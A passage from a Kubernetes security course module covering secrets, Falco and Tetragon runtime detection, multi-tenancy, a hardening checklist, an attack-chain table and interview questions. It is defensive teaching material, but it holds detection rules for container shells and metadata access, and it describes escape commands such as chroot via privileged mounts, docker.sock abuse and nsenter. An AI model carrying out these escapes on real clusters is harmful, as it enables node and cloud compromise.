  - kms: { apiVersion: v2, name: aws-kms, endpoint: unix:///var/run/kmsplugin/socket.sock }   # envelope encryption (Module 13 §7)
  - identity: {}                                                                                # read old plaintext during migration
```
- Prefer an external store (Vault, AWS Secrets Manager, GCP Secret Manager) synced by **External Secrets Operator**, or mounted by the **Secrets Store CSI driver**, with per-pod workload identity (IRSA/EKS Pod Identity, GKE Workload Identity, Azure Workload Identity). Better still is dynamic, short-lived credentials (Module 15).
- `automountServiceAccountToken: false` on SAs that don't call the API.
- Audit `get/list/watch` on secrets, and alert on any human or new SA reading production secrets.

---

## 10. Runtime security: Falco, eBPF and Tetragon

### How it works

Preventive controls reduce what can happen. Runtime security **observes what does happen** at the syscall level and flags behavior that should never occur in a container: a shell spawned by a web server, a write below `/etc`, a connection to the metadata IP, `nsenter`/`mount`, reading `/var/run/secrets/.../token` by an unexpected process.

```
 container process ──syscalls──► kernel ──(eBPF probe / kmod)──► Falco engine ──rules──► alert (stdout, gRPC, Falcosidekick → Slack/SIEM)
                                         └──(eBPF kprobes, LSM hooks)──► Tetragon ──TracingPolicy──► event or in-kernel SIGKILL / override
```

### Falco rule (detect)

```yaml
- rule: Shell spawned by web server in container
  desc: A web/app process started an interactive shell, likely RCE
  condition: >
    spawned_process and container and proc.name in (bash, sh, ash, dash, zsh) and
    proc.pname in (node, java, python3, gunicorn, php-fpm, nginx)
  output: "Shell in container (user=%user.name cmd=%proc.cmdline parent=%proc.pname pod=%k8s.pod.name ns=%k8s.ns.name image=%container.image.repository)"
  priority: WARNING
  tags: [container, mitre_execution, T1059]

- rule: Contact cloud metadata from container
  condition: outbound and container and fd.sip = "169.254.169.254" and not proc.name in (aws-node, kube2iam)
  output: "IMDS access from container (cmd=%proc.cmdline pod=%k8s.pod.name)"
  priority: NOTICE
```

### Tetragon policy (enforce)

```yaml
apiVersion: cilium.io/v1alpha1
kind: TracingPolicy
metadata: { name: no-nsenter-or-mount-in-web }
spec:
  kprobes:
  - call: "sys_setns"
    syscall: true
    selectors:
    - matchNamespaces: [ { namespace: Pid, operator: NotIn, values: ["host_ns"] } ]
      matchActions: [ { action: Sigkill } ]
```
(Enforcement in the kernel closes the race between "detect" and "respond", but test it carefully. A wrong selector kills legitimate processes.)

### Detection engineering notes

Tune by workload: distroless images make "a shell was spawned" a near-zero false-positive signal. Treat runtime alerts as **incident triggers** (Module 17): snapshot the pod (`kubectl debug`, container checkpoint), cordon the node, and preserve the audit logs.

---

## 11. Multi-tenancy

```
 soft multi-tenancy (trusted teams)                    hard multi-tenancy (untrusted code / customers)
 ───────────────────────────────────                   ───────────────────────────────────────────────
 namespace per team + RBAC + ResourceQuota/LimitRange   cluster (or node pool) per tenant
 PSA restricted + policy engine                         sandboxed runtimes: gVisor / Kata (RuntimeClass)
 NetworkPolicy default-deny                             dedicated nodes via taints/tolerations + affinity
 per-namespace workload identity                        virtual control planes (vcluster) or separate clusters
 shared nodes, shared kernel                            separate kernels (VM boundary)
```
Cluster-scoped resources (CRDs, webhooks, ClusterRoles, nodes, PersistentVolumes, `IngressClass`) are shared and are where tenants collide. Any tenant with `create pods` + weak admission = node root = access to every tenant's pods on that node. The kubelet's **NodeRestriction** admission plugin limits what a compromised node can modify (only its own Node object and pods bound to it), but it doesn't stop it from reading secrets of pods scheduled on it.

---

## 12. Cluster hardening checklist

**Control plane**
- [ ] API server endpoint private or IP-restricted; anonymous auth off or no bindings for `system:anonymous`/`system:unauthenticated`
- [ ] Human access via OIDC/SSO with groups; no shared admin kubeconfigs; `system:masters` certs never issued to humans
- [ ] Audit logging enabled with a policy that captures RBAC, secrets, exec, pods (RequestResponse for sensitive resources), shipped off-cluster
- [ ] etcd: TLS + client cert auth, not reachable from nodes or pods; encryption at rest with KMS v2; encrypted backups
- [ ] Admission: PSA `restricted` (baseline minimum) everywhere except vetted system namespaces; policy engine for image provenance and registries; `failurePolicy: Fail`

**Nodes**
- [ ] kubelet `anonymous-auth=false`, `authorization-mode=Webhook`, `read-only-port=0`, `protectKernelDefaults`, `--seccomp-default`
- [ ] Minimal, immutable OS (Bottlerocket, Flatcar, COS, Talos), auto-patched; cgroup v2
- [ ] IMDSv2 with hop limit 1 (or metadata blocked) and per-pod cloud identity (IRSA/Pod Identity/Workload Identity)
- [ ] No SSH or bastions; break-glass via SSM/IAP with audit

**Workloads**
- [ ] Non-root, `allowPrivilegeEscalation: false`, drop ALL caps, `readOnlyRootFilesystem`, seccomp `RuntimeDefault`
- [ ] No `hostPath`, host namespaces, `hostPort`, or runtime sockets
- [ ] `automountServiceAccountToken: false` unless needed; one SA per workload; minimal RBAC; no legacy token Secrets
- [ ] Resource requests and limits; PodDisruptionBudgets for availability
- [ ] Signed, digest-pinned images from approved registries; CI scanning with fix SLAs

**Network and secrets**
- [ ] Default-deny NetworkPolicy per namespace; egress controls including metadata IPs; mTLS for service-to-service traffic
- [ ] External secret store with short-lived credentials; secrets via volumes, not env

**Detection and response**
- [ ] Runtime detection (Falco/Tetragon/vendor) + audit-log detections (privileged pod, cluster-admin binding, exec, secret reads)
- [ ] Regular posture scans: `kube-bench` (CIS Benchmark), `kubeaudit`, `trivy k8s`, RBAC analysis (Lab 14a), `kube-hunter` from inside a pod
- [ ] An IR runbook for "compromised pod" and "compromised node" (isolate with NetworkPolicy, cordon/drain, snapshot, rotate SA tokens and secrets)

---

## 13. Putting it together: an end-to-end attack chain and where each control bites

A realistic chain against the Lab 14a cluster, with the control that breaks each step and the signal that detects it:

```
 step                                        breaks it                                   detects it
 ─────────────────────────────────────────── ─────────────────────────────────────────── ──────────────────────────────────────
 1. RCE in frontend (deserialization, M07)   input validation, patched deps (M07, M12)  WAF / app logs, Falco "shell in container"
 2. read SA token from the pod filesystem    automountServiceAccountToken: false        Falco: read of .../serviceaccount/token by
                                                                                         an unexpected process
 3. `kubectl auth can-i --list`              —                                          audit: SelfSubjectRulesReview from a pod SA
 4. create privileged hostPath pod           RBAC (no create pods) + PSA restricted     audit: create pods w/ privileged/hostPath;
                                                                                         admission denial events
 5. nsenter / chroot into the node           seccomp, no caps, non-root, PSA            Falco/Tetragon: setns/mount in container
 6. steal kubelet creds, read every pod's    NodeRestriction (limits writes),           audit: kubelet identity doing unusual reads
    secrets on the node                      node isolation for sensitive workloads
 7. node IMDS → node IAM role (M13)          IMDSv2 hop limit 1, NetworkPolicy egress   GuardDuty InstanceCredentialExfiltration
 8. legacy token → bind cluster-admin        no legacy tokens, no `bind` for bots       audit: create clusterrolebinding cluster-admin
 9. persistence: DaemonSet / mutating        admission on DaemonSets, RBAC on webhook   audit: new DaemonSet in kube-system,
    webhook / static pod                     configs, immutable nodes                   webhook config changes, file integrity
10. exfiltrate secrets / pivot to cloud      egress policy, KMS-encrypted secrets,      VPC flow logs, DNS logs, cloud audit
                                             least-privilege workload identity
```

Two lessons from mapping it out:
- **Each preventive control removes an edge from the graph.** You don't need all of them to stop *this* chain, but every one you skip is an edge the next chain can use. Lab 14a's analyzer is how you check which edges are still present.
- **Detection is cheapest where behavior is most abnormal.** "A web server spawned a shell" (step 1) and "a workload SA created a privileged pod" (step 4) are high-signal, low-noise alerts. "Someone read a secret" is noisy unless you scope it.

### Enforcing image provenance at admission (supply-chain tie-in)

```yaml
apiVersion: kyverno.io/v1
kind: ClusterPolicy
metadata: { name: verify-acme-images }
spec:
  validationFailureAction: Enforce
  webhookTimeoutSeconds: 15
  rules:
  - name: only-signed-acme-images-by-digest
    match: { any: [ { resources: { kinds: [Pod] } } ] }
    verifyImages:
    - imageReferences: ["ghcr.io/acme/*"]
      mutateDigest: true          # rewrite tag → digest so what was verified is what runs
      verifyDigest: true
      attestors:
      - entries:
        - keyless:
            issuer: https://token.actions.githubusercontent.com
            subject: "https://github.com/acme/*/.github/workflows/release.yml@refs/heads/main"
            rekor: { url: https://rekor.sigstore.dev }
  - name: no-other-registries
    match: { any: [ { resources: { kinds: [Pod] } } ] }
    validate:
      message: "images must come from ghcr.io/acme"
      pattern:
        spec:
          containers: [ { image: "ghcr.io/acme/*" } ]
          =(initContainers): [ { image: "ghcr.io/acme/*" } ]
```
Why `mutateDigest` matters: verifying `api:1.4` and then letting the kubelet pull `api:1.4` again is a TOCTOU race. The tag can move between the check and the pull. Pinning the verified digest into the pod spec closes it.

### Threat model at a glance (STRIDE, Module 01)

| STRIDE | Kubernetes example | Primary controls |
|---|---|---|
| **S**poofing | stolen SA token / kubeconfig used from outside; forged service identity | bound tokens, OIDC for humans, mTLS identities (M15), API endpoint restrictions |
| **T**ampering | mutating webhook injecting a malicious sidecar; image tag swapped | RBAC on webhook configs, signed images + digest pinning, GitOps drift detection |
| **R**epudiation | `kubectl exec` with a shared admin kubeconfig | per-user OIDC identities, audit logs off-cluster, SourceIdentity-style attribution |
| **I**nformation disclosure | `list secrets`, etcd backups, env-var secrets in crash dumps | narrow RBAC, encryption at rest, external secret stores, file mounts |
| **D**enial of service | pods without limits; webhook outage with `failurePolicy: Fail`; fork bombs | requests/limits, quotas, `pids.max`, HA webhooks, API priority and fairness |
| **E**levation of privilege | create pods → privileged/hostPath; `bind`/`escalate`; kernel CVEs | PSA restricted, RBAC analysis, seccomp, patching, sandboxes |

---

## Defense-in-depth summary

| Control | Layer | Stops | Does NOT stop |
|---|---|---|---|
| Distroless / minimal image | Image | Post-RCE tooling (no shell, curl, apt); many CVEs | The RCE itself; attacker-brought static binaries |
| Non-root `USER` + `runAsNonRoot` | Image / pod | Root-dependent escapes; writes to root-owned paths | Kernel exploits that go from any UID to root |
| `allowPrivilegeEscalation: false` | Pod | setuid binaries / file caps gaining privileges (`no_new_privs`) | Already-privileged processes |
| Drop ALL capabilities | Pod | `SYS_ADMIN`/`NET_RAW`/`SYS_PTRACE`-based escapes and attacks | Bugs that need no caps |
| seccomp `RuntimeDefault` | Pod / kubelet | Most kernel-exploit syscalls (`unshare`, `keyctl`, `bpf`...), shocker | Bugs in allowed syscalls |
| PSA `restricted` / policy engine | Admission | Privileged, hostPath, host namespaces, root pods, for anyone with `create pods` | Static pods; pods in exempt namespaces; runtime exploits |
| Least-privilege RBAC, no legacy tokens | API authz | SA token → cluster-admin escalation chains | Abuse of permissions that are legitimately granted |
| `automountServiceAccountToken: false` | Pod | API access after app RCE | Attacks that don't need the API |
| NetworkPolicy default deny + egress controls | Network | Lateral movement, metadata access, exfil to arbitrary hosts | `hostNetwork` pods; allowed paths; DNS tunneling without DNS policy |
| etcd encryption at rest (KMS) | Data | Secret disclosure from etcd disk/backups | API reads by authorized principals |
| Image signing + admission verification | Supply chain | Unknown or tampered images | Malicious code built by your own pipeline |
| Runtime detection (Falco/Tetragon) | Runtime | Undetected post-exploitation (shells, nsenter, IMDS access); optional in-kernel kill | Attacks that look like normal behavior |
| gVisor / Kata / separate nodes or clusters | Isolation | Kernel-exploit escapes across tenants | Misconfig inside the sandbox; API-level RBAC abuse |
| Patching nodes and runtimes | Platform | Known kernel/runc escapes (Dirty Pipe, Leaky Vessels) | 0-days |

## Common mistakes engineers make

1. **"It's in a container, so it's isolated"** while running as root with `privileged: true` because "the app needed to bind a port" or "it fixed a permission error".
2. **Mounting `docker.sock`** into CI runners or monitoring agents.
3. **Granting `create pods` (or edit on Deployments) casually**, without realizing it means "any SA in the namespace" and, without PSA, "node root".
4. **`list secrets` "for discovery"**: it returns every secret value.
5. **Leaving the default SA token mounted** in every pod, and binding roles to the `default` SA.
6. **No Pod Security labels**: PSA is built in and free, but does nothing until you label namespaces.
7. **Hand-rolled admission webhooks** that check only `containers`, fail open, or exempt namespaces in code.
8. **Assuming NetworkPolicy works** on a CNI that doesn't enforce it, and never testing with a deny-all canary.
9. **Base64 = encrypted** thinking; etcd without encryption at rest; secrets in env vars.
10. **`:latest` tags and unpinned base images**; no rebuild cadence, so CVEs pile up.
11. **`rm` of secrets in a later Dockerfile layer**, or secrets as `ARG`/`ENV`.
12. **Node IAM roles reachable from every pod** via IMDS (hop limit 2 on EKS nodes without IRSA/Pod Identity).
13. **cluster-admin for CI/CD and dashboards**; one leaked kubeconfig = everything.
14. **No audit logs** or audit logs nobody queries.

## Labs

| Lab | What you do | Difficulty | Time |
|---|---|---|---|
| [14a — RBAC escalation analyzer](labs/rbac-escalation-analyzer/LAB.md) | Build a who-can-become-whom graph from YAML; find frontend SA → NODE (hostPath via create pods) and → CLUSTER-ADMIN (legacy token + bind); patch | ★★★☆☆ | 2–3 h |
| [14b — Admission webhook](labs/admission-webhook/LAB.md) | Exploit 5 bugs in a hand-rolled validating webhook with 13 malicious pods; write a fail-closed policy that still admits hardened pods | ★★★☆☆ | 2 h |
| [14c — Dockerfile linter & layer forensics](labs/dockerfile-linter/LAB.md) | Recover secrets from image layers, history and config; build a linter for root, `:latest` and secrets; harden with multi-stage + secret mounts | ★★☆☆☆ | 1.5–2 h |

Run all three: `bash scripts/test-labs.sh 14`

## Interview questions

<details><summary>1. What is a container, technically?</summary>

A normal Linux process (tree) that the runtime (runc via containerd/CRI-O) starts with: new namespaces (mount, PID, net, UTS, IPC, cgroup, optionally user and time) so it has its own view of the system; a cgroup with resource limits; a reduced capability set; a seccomp-bpf syscall filter; an AppArmor/SELinux profile; and a root filesystem assembled by overlayfs from read-only image layers plus a writable upper layer. It shares the host kernel, and without user namespaces its UID 0 is the host's UID 0.
</details>

<details><summary>2. Walk me through three ways to escape a misconfigured container.</summary>

(1) `privileged: true`: all capabilities, no seccomp or LSM, host devices visible, so `mount /dev/sda1 /mnt && chroot /mnt`. (2) A mounted runtime socket (`/var/run/docker.sock`): ask the daemon to start a privileged container with `-v /:/host --pid=host` and chroot into it. (3) `hostPath: /` (or `/etc`, `/var/lib/kubelet`, `/etc/kubernetes/manifests`): write cron jobs, SSH keys or a static pod manifest. Others: `CAP_SYS_ADMIN` + cgroup v1 `release_agent`; `hostPID` + root + `nsenter -t 1`; `CAP_DAC_READ_SEARCH` with `open_by_handle_at` (shocker); kernel and runtime CVEs (Dirty Pipe, runc CVE-2019-5736 / CVE-2024-21626).
</details>

<details><summary>3. Why is <code>create pods</code> in a namespace such a powerful permission?</summary>

Because the pod spec lets the creator pick the `serviceAccountName`, and there's no separate "use SA" check, the creator can run code as any ServiceAccount in that namespace and read its token. Mounting secrets as volumes reads any secret in the namespace. If admission allows it, the creator can also request `privileged`, `hostPath`, `hostPID` or `hostNetwork` and use `nodeName` to target a specific node: root on the node, then the kubelet's credentials and every pod on that node. The same applies to anything that creates pods (Deployments, Jobs, CronJobs, DaemonSets).
</details>

<details><summary>4. Explain the RBAC <code>escalate</code> and <code>bind</code> verbs.</summary>

Kubernetes prevents privilege escalation through RBAC objects: you can only create or update a Role/ClusterRole containing permissions you already have, and only create a binding to a role whose permissions you already have. `escalate` on roles/clusterroles lifts the first restriction (you can write any rule into a role). `bind` on a specific role lifts the second (you can bind it even if you don't hold its permissions). So `bind` on `clusterroles` plus `create clusterrolebindings` = bind `cluster-admin` to yourself.
</details>

<details><summary>5. How do bound ServiceAccount tokens differ from legacy ones, and why does it matter?</summary>

Legacy tokens are JWTs stored in Secrets with no expiry and no audience, valid until the Secret or SA is deleted, readable by anyone who can read secrets, and they leak into backups. Bound tokens come from the TokenRequest API and are projected into pods. They have an audience, an expiry (about 1h, refreshed by the kubelet; by default the API server extends auto-mounted tokens to up to a year for compatibility and warns on stale use), and are bound to the pod object, so they stop working when the pod is deleted. A stolen bound token is a time-limited, revocable credential. A stolen legacy token is a permanent one. Since 1.24 legacy tokens aren't auto-created, and since 1.30 unused ones are auto-cleaned.
</details>

<details><summary>6. What do the Pod Security Standards levels enforce, and how do you roll them out?</summary>

`privileged` = no restrictions. `baseline` blocks the known escalations: privileged, host namespaces, hostPath, hostPort, adding capabilities outside a short allowlist (the Docker defaults minus `NET_RAW`), unsafe sysctls, and loosened LSM settings. `restricted` adds non-root, `allowPrivilegeEscalation: false`, drop ALL capabilities, a seccomp profile, and restricted volume types. Roll out by labeling namespaces with `audit` and `warn` at the target level, fix the warnings, use `kubectl label --dry-run=server` to see what would fail, then set `enforce`. Pin `enforce-version` for predictability or use `latest` deliberately.
</details>

<details><summary>7. You're writing a validating admission webhook. What design mistakes do you avoid?</summary>

Check all container lists (`containers`, `initContainers`, `ephemeralContainers`) and compute effective values (container-level overrides pod-level, and missing `runAsNonRoot` means the image default, possibly root). Use strict matching (any `hostPath`, not just `/`). Fail closed both in code (exceptions mean deny) and in config (`failurePolicy: Fail`), with HA replicas and a short timeout. Keep exemptions in `namespaceSelector`, owned by admins, not in the code. Exclude the webhook's own namespace to avoid deadlock. Include UPDATE and the `pods/ephemeralcontainers` subresource. Protect the webhook configuration objects with RBAC and audit them. Consider in-process ValidatingAdmissionPolicy (CEL) for simple rules to remove the availability dependency.
</details>

<details><summary>8. How does an attacker go from RCE in a pod to cloud account compromise?</summary>

Two common routes. (1) The node's instance metadata service: if the pod can reach `169.254.169.254` (IMDSv1, or IMDSv2 with hop limit ≥2), it gets the node's IAM role credentials, which often include ECR pull, EBS/ENI management or worse. (2) The pod's own cloud identity (IRSA / Pod Identity / Workload Identity) if it's over-privileged. Then the Module 13 escalation paths apply. Mitigate with IMDSv2 hop limit 1 or blocking metadata with NetworkPolicy, per-pod least-privilege identities, and cloud-side detections (GuardDuty for EKS, credential use outside the node).
</details>

<details><summary>9. What are the security properties and limits of NetworkPolicy?</summary>

It's an L3/L4 allowlist that selects pods by label and namespace. Once a pod is selected for a direction, everything not allowed is denied. It's enforced by the CNI, and silently ignored if the CNI doesn't support it. Limits: no identity or L7 awareness (use a mesh or Cilium L7), `hostNetwork` pods bypass it, policy is additive (no deny rules in the core API, though Calico/Cilium and AdminNetworkPolicy add them), and DNS-based exfiltration needs DNS egress controls. Always start with default deny per namespace, then allow DNS, then specific flows. Test by trying to `curl` blocked destinations.
</details>

<details><summary>10. How should secrets be handled in Kubernetes?</summary>

Enable encryption at rest for Secrets with a KMS v2 provider (envelope encryption). Restrict `get/list/watch` on secrets tightly (list returns values), and remember that `create pods` in a namespace implies access to its secrets. Prefer external stores (Vault, cloud secret managers) via External Secrets Operator or the Secrets Store CSI driver, with per-pod workload identity, and ideally dynamic, short-lived credentials. Mount secrets as files, not env vars. Disable SA token automount where it isn't needed. Audit secret reads.
</details>

<details><summary>11. What does Falco do and how is Tetragon different?</summary>

Falco consumes syscall events (via an eBPF probe or a kernel module), enriches them with container and Kubernetes metadata, and evaluates rules ("shell spawned in container", "write below /etc", "outbound to metadata IP") to raise alerts. It's detection. Tetragon (Cilium) also uses eBPF (kprobes, tracepoints, LSM hooks) with Kubernetes-aware selectors, but can **enforce in the kernel**: send SIGKILL or override a return value synchronously. That closes the gap between detection and response, at the cost of riskier policies.
</details>

<details><summary>12. What's in a <code>docker history</code> that can hurt you, and how do you build images without leaking secrets?</summary>

History records every instruction, including the values of build ARGs used by RUN steps. The config records ENV. Each layer is a tar that keeps files even if later layers delete them (whiteouts only hide them). To build safely, use BuildKit secret mounts (`RUN --mount=type=secret`), a default-deny `.dockerignore`, and multi-stage builds that copy only artifacts to the final stage. Never put secrets in ENV or ARG. Scan images for secrets (Trivy, trufflehog) in CI, and rotate anything that ever shipped.
</details>

<details><summary>13. How would you secure the kubelet?</summary>

`--anonymous-auth=false`, `--authorization-mode=Webhook` (delegating to the API server's RBAC via SubjectAccessReview), `--read-only-port=0`, client cert authentication from the API server, `--protect-kernel-defaults`, the NodeRestriction admission plugin on the API server, `serverTLSBootstrap` with approved serving certs, and `--seccomp-default`. Restrict `nodes/proxy` in RBAC, since it proxies to the kubelet API including exec. Managed Kubernetes generally configures these, but verify with kube-bench.
</details>

<details><summary>14. How would you run untrusted customer code on Kubernetes?</summary>

Don't rely on namespaces. Use a sandboxed runtime per pod (gVisor via `RuntimeClass`, or Kata/Firecracker microVMs), dedicated node pools for untrusted workloads (taints and tolerations), no service account token, no cloud identity, and metadata blocked. Default-deny NetworkPolicy with egress only through an allowlisting proxy. PSA `restricted` with seccomp. Strict resource quotas and timeouts. Ideally separate clusters or accounts per tenant tier. Monitor with runtime detection and assume escape attempts will happen.
</details>

<details><summary>15. Your runtime tool alerts "shell spawned in container" in production. What do you do?</summary>

Triage: identify the pod, image, parent process and command line. Check whether it's a known debug session (`kubectl exec` by an on-call engineer shows up in the audit log). If it isn't explained, contain: apply a deny-all NetworkPolicy to the pod (keep it running for forensics), cordon the node, and capture evidence (container checkpoint, `/proc`, filesystem diff via `docker diff`/`crictl`, audit logs, runtime events). Assess scope: SA token permissions (what could it reach?), cloud identity use, other pods on the node, and secrets it could read. Eradicate (rotate SA tokens and secrets, redeploy from a known-good image, patch the RCE) and run a post-incident review. Module 17 covers the full process.
</details>

<details><summary>16. What's the difference between soft and hard multi-tenancy, and what's shared that people forget?</summary>

Soft: trusted tenants (internal teams) separated by namespaces, RBAC, quotas, PSA and NetworkPolicy on shared nodes. Hard: untrusted tenants, which need separate kernels (sandboxed runtimes or separate VMs/nodes) and often separate clusters. People forget cluster-scoped shared resources (CRDs and their controllers, admission webhooks, ClusterRoles, StorageClasses/PVs, IngressClasses), node-level sharing (a node compromise exposes every pod and secret scheduled there), shared DNS, and the control plane itself as a noisy-neighbor and DoS surface.
</details>

## Further reading

- Kubernetes docs: *Pod Security Standards*, *Pod Security Admission*, *Using RBAC Authorization* (especially "Privilege escalation prevention and bootstrapping"), *RBAC Good Practices*, *Securing a Cluster*, *Encrypting Confidential Data at Rest*, *Service Account tokens*, *Auditing* — https://kubernetes.io/docs/concepts/security/
- NSA/CISA, *Kubernetes Hardening Guide* (v1.2, 2022); CIS Kubernetes Benchmark (kube-bench)
- Liz Rice, *Container Security* (O'Reilly, 2020) and the talk "Containers from Scratch"
- `man 7 namespaces`, `man 7 capabilities`, `man 7 cgroups`, `man 2 seccomp`; Docker docs: *Seccomp security profiles*, *Rootless mode*
- Felix Wilhelm's cgroup `release_agent` escape (2019); Unit 42 on CVE-2022-0492; Snyk Labs, *Leaky Vessels* (CVE-2024-21626); runc CVE-2019-5736 advisory
- Rory McCune's blog (raesene.github.io) on Kubernetes RBAC and kubelet quirks; Bishop Fox, *Bad Pods: Kubernetes Pod Privilege Escalation*
- Falco rules reference; Tetragon docs (*TracingPolicy*); Kyverno and OPA Gatekeeper policy libraries; Sigstore cosign docs
- Microsoft *Threat Matrix for Kubernetes*; MITRE ATT&CK Containers matrix

## Ethics & legal note

Only attack containers and clusters **you own** (a local kind cluster, a lab VM) or have **written authorization** to test. Scanning the internet for open kubelets or API servers and "just checking" `/pods` is unauthorized access, and so is running images or commands on someone else's cluster through a misconfiguration you discovered. Report exposed clusters through the owner's disclosure channel. The labs in this module are simulations that bind only to `127.0.0.1`, and the real-cluster instructions target throwaway kind clusters on your own machine. Delete them when you're done.
